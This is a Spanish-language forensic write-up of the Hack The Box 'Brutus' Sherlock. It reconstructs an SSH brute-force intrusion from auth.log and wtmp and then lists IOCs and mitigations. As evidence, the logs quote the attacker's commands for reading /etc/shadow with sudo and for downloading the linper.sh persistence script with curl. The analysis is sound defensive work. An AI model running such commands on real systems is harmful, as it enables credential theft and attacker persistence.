# Brutus — Hack The Box Sherlock (DFIR)

- **Categoría:** Sherlock (Blue Team / Linux Log Forensics)
- **Sistema analizado:** Ubuntu AWS (`ip-172-31-35-28`, kernel `6.2.0-1017-aws`)
- **Artefactos:** `auth.log` (autenticación PAM/SSH/sudo) y `wtmp` (registro binario de sesiones)
- **Herramientas:** `grep`, `awk`, [`scripts/utmp.py`](scripts/utmp.py)

---

## 1. Escenario

Investigación forense sobre un servidor Linux comprometido tras exposición del servicio SSH. El objetivo es reconstruir la línea temporal exacta del ataque: IP origen, método de acceso inicial, escalada, usuario backdoor y herramienta de persistencia descargada.

---

## 2. Metodología y Análisis

### 2.1. Parseo binario de `wtmp` con `utmp.py`

El archivo `wtmp` no es texto plano; para extraer inicios de sesión, TTYs (`pts/0`, `pts/1`), direcciones IP y tiempos exactos de conexión/desconexión ejecutamos:

```bash
python3 scripts/utmp.py wtmp > wtmp_timeline.csv
```

En `wtmp` se observa actividad previa legítima del administrador desde `203.101.190.9` (usuario `ubuntu` y `root` en enero/febrero) y el patrón anómalo posterior en `auth.log`.

### 2.2. Correlación de intrusión y persistencia en `auth.log`

Filtramos sesiones aceptadas, creación de cuentas y ejecuciones `sudo`:

```bash
grep -iE "Accepted|useradd|usermod|sudo" auth.log
```

Eventos clave extraídos del log (`ip-172-31-35-28`):

```text
Mar  6 06:19:54 sshd[1465]: Accepted password for root from 203.101.190.9 port 42825 ssh2
Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
Mar  6 06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:34:18 useradd[2592]: new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash, from=/dev/pts/1
Mar  6 06:35:15 usermod[2628]: add 'cyberjunkie' to group 'sudo'
Mar  6 06:37:34 sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2
Mar  6 06:37:57 sudo: cyberjunkie : TTY=pts/1 ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
Mar  6 06:39:38 sudo: cyberjunkie : TTY=pts/1 ; USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

---

## 3. Indicadores de Compromiso (IOCs)

| Indicador | Valor observado | Contexto |
| :--- | :--- | :--- |
| **IP atacante** | `65.2.161.68` | Fuerza bruta SSH exitosa contra `root` |
| **IP legítima** | `203.101.190.9` | Sesiones administrativas previas (`ubuntu` / `root`) |
| **Cuenta backdoor** | `cyberjunkie` (`UID=1002`) | Añadida al grupo `sudo` desde `/dev/pts/1` |
| **Exfiltración local** | `/usr/bin/cat /etc/shadow` | Lectura de hashes locales con `sudo` |
| **Persistencia** | `linper.sh` (`montysecurity/linper`) | Descargada vía `curl` a las `06:39:38` |

---

## 4. Mitigación Recomendada

1. Desactivar `PermitRootLogin` y `PasswordAuthentication` en `/etc/ssh/sshd_config` (usar exclusivamente llaves SSH Ed25519).
2. Implementar `Fail2ban` o reglas de firewall para bloquear intentos repetidos sobre el puerto `22`.
3. Auditar cuentas en `/etc/passwd`, `/etc/shadow` y membresías del grupo `sudo`, además de monitorizar descargas directas vía `curl`/`wget` en logs PAM/auditd.
